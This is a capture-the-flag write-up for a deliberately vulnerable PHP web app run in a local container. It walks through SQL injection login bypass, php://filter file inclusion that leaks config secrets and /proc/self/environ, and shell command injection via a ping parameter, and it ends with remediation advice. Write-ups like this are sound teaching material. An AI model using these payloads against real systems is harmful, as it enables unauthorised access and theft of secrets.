# NeonVault — Official Writeup

**Type:** Web
**Difficulty:** Easy / Medium
**Chain:** Recon → Source leak → SQLi auth bypass → LFI (`php://filter`) → OS command injection → `FLAG`

> Replace `http://localhost:8080` below with wherever you mapped the container.
> All commands assume a fresh container.

---

## 0. Setup

```bash
docker build -t neonvault-ctf .
# FLAG is required at runtime — the container won't start without it.
docker run -d --rm -p 8080:80 -e FLAG='HTB{your_flag_here}' neonvault-ctf
```

---

## 1. Recon

Pull the landing page and look at the HTML source:

```bash
curl -s http://localhost:8080/ | grep -A6 'DEV NOTES'
```

```
DEV NOTES (remove before launch!):
  - migrated auth to sqlite, looks good
  - TODO: delete the old backup file  login.php.bak  from webroot, it's still there
  - TODO: parameterize the login query
```

Two leads: there is a **leftover backup file**, and the login query is built by
string concatenation (i.e. probably injectable). Confirm with `robots.txt`:

```bash
curl -s http://localhost:8080/robots.txt
```

```
User-agent: *
Disallow: /login.php.bak
Disallow: /dashboard.php
Disallow: /admin.php
```

`robots.txt` hands us the interesting endpoints: the backup, an authenticated
dashboard, and an admin panel.

---

## 2. Source disclosure

`.bak` files are **not** parsed by PHP — Apache serves them as plain text, so we
can read the application source:

```bash
curl -s http://localhost:8080/login.php.bak
```

The key line:

```php
$sql = "SELECT * FROM users WHERE username='$user' AND password='" . md5($pass) . "'";
$row = $db->query($sql)->fetch(PDO::FETCH_ASSOC);
```

`$user` is concatenated straight into the query with no escaping. The backend is
SQLite. Classic **SQL injection auth bypass**.

---

## 3. Foothold — SQL injection auth bypass

We comment out the password check. Payload for the username:

```
admin' -- 
```

(Note the trailing space — SQLite requires whitespace after `--` for a comment.)

The resulting query becomes:

```sql
SELECT * FROM users WHERE username='admin' -- ' AND password='<md5>'
```

Everything after `--` is ignored, so it returns the `admin` row and logs us in.
Do it with `curl`, saving the session cookie:

```bash
curl -s -i -c jar.txt http://localhost:8080/login.php \
  --data-urlencode "username=admin' -- " \
  --data-urlencode "password=x" | grep -iE 'location|set-cookie'
```

```
set-cookie: PHPSESSID=...
location: dashboard.php
```

We are authenticated as **admin** (the session `role` is taken from the DB row).

---

## 4. LFI via `php://filter`

`dashboard.php` includes a user-controlled path:

```php
$page = $_GET['page'] ?? 'pages/home.php';
if (strpos($page, '..') !== false) { die('Path traversal detected.'); }
include $page;          // <-- LFI
```

The only filter is a naive `..` block. It does **not** stop PHP stream wrappers,
so we use `php://filter` to base64-encode and exfiltrate source files without
executing them.

### 4a. Leak the diagnostics token from `config.php`

```bash
curl -s -b jar.txt \
  "http://localhost:8080/dashboard.php?page=php://filter/convert.base64-encode/resource=/var/www/html/config.php" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
```

> Use an absolute `resource=` path — under Apache + mod_php the working
> directory is not guaranteed to be the docroot, so a bare `config.php` may not
> resolve. The `..` filter does not block absolute paths.

```php
<?php
define('DB_PATH', '/var/www/data/vault.db');
define('ADMIN_TOKEN', 'nv_d14gn0st1cs_7e9c1f2a44b8');
```

We now have `ADMIN_TOKEN = nv_d14gn0st1cs_7e9c1f2a44b8`.

### 4b. Read `admin.php` to find the next sink

```bash
curl -s -b jar.txt \
  "http://localhost:8080/dashboard.php?page=php://filter/convert.base64-encode/resource=/var/www/html/admin.php" \
  | grep -oE '[A-Za-z0-9+/=]{200,}' | base64 -d
```

The relevant part:

```php
if (!hash_equals(ADMIN_TOKEN, $token)) { http_response_code(403); die('Invalid diagnostics token.'); }
...
$out = shell_exec("ping -c 1 " . $host . " 2>&1");   // <-- command injection
```

So `admin.php` needs (1) an admin session — we have it — and (2) the token —
we just leaked it. And the `host` parameter is passed unsanitized to
`shell_exec`. **Command injection.**

---

## 5. RCE → read the flag

The flag is only in the process environment (`FLAG`), so we inject a shell
command to print it. The diagnostics panel runs `ping -c 1 <host>`; we append a
second command:

```bash
curl -s -b jar.txt -G "http://localhost:8080/admin.php" \
  --data-urlencode "token=nv_d14gn0st1cs_7e9c1f2a44b8" \
  --data-urlencode "host=127.0.0.1; printenv FLAG" \
  | sed -n 's/.*<pre class="out">\(.*\)<\/pre>.*/\1/p'
```

The injected command runs as:

```
ping -c 1 127.0.0.1; printenv FLAG 2>&1
```

Output:

```
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.041 ms
...
HTB{whatever_FLAG_the_organizer_set}
```

**Flag captured.** 🚩

Other injection payloads that work just as well: `127.0.0.1 && env`,
`$(env)`, `;/usr/bin/env`, `;cat /proc/self/environ`.

---

## Alternative / unintended paths

- **LFI straight to the environment.** Because the flag lives in the Apache
  worker environment, once you have a session you can skip the command injection
  entirely and read `/proc/self/environ`:

  ```bash
  curl -s -b jar.txt \
    "http://localhost:8080/dashboard.php?page=php://filter/convert.base64-encode/resource=/proc/self/environ" \
    | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d | tr '\0' '\n' | grep FLAG
  ```

  This still requires the SQLi foothold (the dashboard is auth-gated), so it is a
  legitimate shortcut from LFI → flag rather than a free win.

- **Absolute-path LFI.** The `..` filter does not block absolute paths, so
  `?page=/etc/passwd` reads arbitrary files for enumeration.

---

## Vulnerabilities & remediation

| # | Vulnerability | Location | Fix |
|---|---------------|----------|-----|
| 1 | Source backup exposed in webroot | `login.php.bak` | Don't ship `.bak`/editor temp files; deny them at the web server. |
| 2 | SQL injection (auth bypass) | `login.php` | Use parameterized queries / prepared statements; never concatenate input. |
| 3 | Local File Inclusion | `dashboard.php` `?page=` | Whitelist allowed pages; reject stream wrappers; don't `include` user input. |
| 4 | Secret in readable config | `config.php` | Keep secrets in env/secret store, not source; rotate the token. |
| 5 | OS command injection | `admin.php` `host=` | Avoid shells; use `escapeshellarg()` or a native ICMP library; validate input. |
| 6 | Sensitive data in process env reachable via LFI | runtime | Don't rely on env secrecy when LFI/RCE is possible; minimize worker env. |

Each link in the chain is independently a real bug; together they take an
unauthenticated visitor to full command execution.
